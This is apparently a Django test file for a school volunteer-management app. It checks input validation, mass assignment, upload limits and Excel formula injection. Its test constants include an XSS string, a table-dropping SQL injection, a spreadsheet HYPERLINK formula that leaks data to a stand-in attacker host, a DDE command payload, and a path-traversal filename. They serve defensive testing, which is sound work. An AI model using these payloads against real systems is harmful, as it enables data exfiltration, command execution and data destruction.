"""T-VAL-01/02/03, T-INJ-01/02/03, T-REL-01: input validation and injection."""
import io
from datetime import timedelta
from unittest import mock

from django.test import override_settings
from openpyxl import load_workbook
from rest_framework.test import APIClient

from admin2.models import DailySchoolStatus, VolunteerAssignment
from students.models import Student
from teachers.models import Teacher

from .fixtures import JaagoFixture

XSS = '<img src=x onerror=alert(1)>'
SQLI = "Robert'); DROP TABLE students_student;--"
FORMULA = '=HYPERLINK("http://attacker.invalid/?x="&B1,"Click")'


def volunteer_payload(**extra):
    data = {
        "name": "Synthetic Person", "course": None, "joining_year": 2026, "subject": None,
        "email": "synthetic.person@example.test", "whatsapp_number": "0000000000",
        "free_days": ["Monday"], "password": "Synthetic-Pass-123", "confirm_password": "Synthetic-Pass-123",
    }
    data.update(extra)
    return data


class InputValidationTests(JaagoFixture):
    def test_student_mass_assignment_ignored(self):
        r = self.as_user(self.admin2).post("/api/students/register/", {
            "name": "Mass Assign", "student_class": "3", "school_name": "Test School",
            "roll_no": "FAKE0001", "group": "10", "id": 99999}, format="json")
        self.assertEqual(r.status_code, 201, r.content)
        s = Student.objects.get(name="Mass Assign")
        self.assertNotEqual(s.roll_no, "FAKE0001")
        self.assertEqual(s.group, "3")
        self.assertNotEqual(s.id, 99999)

    def test_volunteer_mass_assignment_ignored(self):
        r = APIClient().post("/api/teachers/register/", volunteer_payload(
            course=self.course.id, subject=self.subject.id, user_id="ADMIN", id=777,
            is_staff=True, is_superuser=True, role="ADMIN2"), format="json")
        self.assertEqual(r.status_code, 201, r.content)
        t = Teacher.objects.get(email="synthetic.person@example.test")
        self.assertNotEqual(t.user_id, "ADMIN")
        self.assertFalse(t.auth_user.is_staff or t.auth_user.is_superuser)
        self.assertEqual(t.auth_user.profile.role, "TEACHER_VOLUNTEER")

    def test_bad_types_return_400_not_500(self):
        client = self.as_user(self.admin2)
        cases = [
            ("/api/students/register/", {"name": None, "student_class": 3, "school_name": []}),
            ("/api/students/register/", {"name": "x" * 10000, "student_class": "3", "school_name": "y"}),
            ("/api/admin2/xp/adjust/", {"volunteer": "abc", "points": "lots", "reason": ""}),
            ("/api/admin2/holidays/", {"date": "not-a-date", "name": None}),
            ("/api/admin2/daily-status/", {"status": {"$ne": 1}}),
        ]
        for path, body in cases:
            with self.subTest(path=path, body=str(body)[:40]):
                self.assertEqual(client.post(path, body, format="json").status_code, 400)

    def test_teacher_login_bad_types(self):
        for body in ({"user_id": ["a"], "password": {"x": 1}}, {"user_id": None, "password": None}):
            with self.subTest(body=body):
                self.assertIn(APIClient().post("/api/teachers/login/", body, format="json").status_code,
                              (400, 401))

    def test_unicode_and_payloads_stored_as_text(self):
        client = self.as_user(self.admin2)
        for name in ("ছাত্র ଛାତ୍ର 学生 🎒", XSS, SQLI):
            with self.subTest(name=name):
                r = client.post("/api/students/register/",
                                {"name": name, "student_class": "2", "school_name": "Test School"}, format="json")
                self.assertEqual(r.status_code, 201, r.content)
                self.assertTrue(Student.objects.filter(name=name).exists())
        self.assertTrue(Student.objects.filter(roll_no="T1001").exists())  # table intact

    def test_manual_xp_has_upper_bound(self):
        r = self.as_user(self.admin2).post("/api/admin2/xp/adjust/", {
            "volunteer": self.vol_a.id, "points": 10**12, "reason": "overflow probe"}, format="json")
        self.assertEqual(r.status_code, 400, "unbounded XP adjustment accepted")

    def test_unknown_student_xp_returns_404(self):
        r = self.as_user(self.admin2).get("/api/students/999999/xp/")
        self.assertEqual(r.status_code, 404)

    def test_unknown_student_history_returns_404(self):
        r = self.as_user(self.admin2).get("/api/students/999999/14-day-history/")
        self.assertEqual(r.status_code, 404)


class ExcelFormulaInjectionTests(JaagoFixture):
    def test_user_text_is_not_exported_as_formula(self):
        Teacher.objects.filter(pk=self.vol_a.pk).update(name=FORMULA)
        VolunteerAssignment.objects.filter(pk=self.assign_a.pk).update(instruction="@SUM(1+1)*cmd|' /C calc'!A0")
        r = self.as_user(self.admin2).get(f"/api/admin2/assignments/export-excel/?date={self.today.isoformat()}")
        self.assertEqual(r.status_code, 200, r.content[:200])
        ws = load_workbook(io.BytesIO(b"".join(r.streaming_content) if r.streaming else r.content)).active
        formulas = [c.coordinate for row in ws.iter_rows() for c in row if c.data_type == "f"]
        self.assertEqual(formulas, [], f"formula cells exported: {formulas}")
        # JAAGO-027: the text is kept exactly as entered (no apostrophe) and is
        # stored as a text cell, so Excel cannot evaluate it as a formula.
        payload = "@SUM(1+1)*cmd|' /C calc'!A0"
        text_cells = {c.value: c for row in ws.iter_rows() for c in row if isinstance(c.value, str)}
        for expected in (FORMULA, payload):
            self.assertIn(expected, text_cells, "formula-like text was altered or missing")
            self.assertEqual(text_cells[expected].data_type, "s", f"{expected!r} is not a text cell")


class UploadTests(JaagoFixture):
    def setUp(self):
        super().setUp()
        import tempfile
        self.tmp = tempfile.mkdtemp(prefix="jaago-audit-media-")
        self.override = override_settings(MEDIA_ROOT=self.tmp)
        self.override.enable()
        tomorrow = self.today + timedelta(days=1)
        DailySchoolStatus.objects.update_or_create(date=tomorrow, defaults={"status": "REGULAR_CLASS", "created_by": self.admin2})
        self.resend = mock.patch("admin2.views.resend.Emails.send", return_value={"id": "mock"})
        self.resend.start()

    def tearDown(self):
        self.resend.stop()
        self.override.disable()
        import shutil
        shutil.rmtree(self.tmp, ignore_errors=True)

    def send(self, filename, content=b"synthetic", content_type="application/octet-stream", volunteer=None):
        from django.core.files.uploadedfile import SimpleUploadedFile
        f = SimpleUploadedFile(filename, content, content_type=content_type)
        return self.as_user(self.admin2).post("/api/admin2/assignments/send/", {
            "volunteer": (volunteer or self.vol_b).id, "assigned_class": "5", "task": "TEACHING",
            "instruction": "upload probe", "attachment": f}, format="multipart")

    def test_disallowed_extensions_rejected(self):
        for name in ("evil.exe", "evil.html", "evil.svg", "evil.pdf.exe", "noext"):
            with self.subTest(name=name):
                self.assertEqual(self.send(name).status_code, 400)

    def test_traversal_filename_stays_in_media_root(self):
        r = self.send("../../../escape.txt")
        if r.status_code in (200, 201):
            import os
            path = VolunteerAssignment.objects.latest("id").attachment.path
            self.assertTrue(os.path.realpath(path).startswith(os.path.realpath(self.tmp)))

    def test_oversized_file_rejected(self):
        self.assertEqual(self.send("big.pdf", b"0" * (10 * 1024 * 1024 + 1)).status_code, 400)

    def test_content_must_match_extension(self):
        """An HTML/script payload renamed to .pdf should be rejected (extension-only check today)."""
        r = self.send("report.pdf", b"<html><script>alert(1)</script></html>", "application/pdf")
        self.assertEqual(r.status_code, 400, "file content is not validated against its extension")
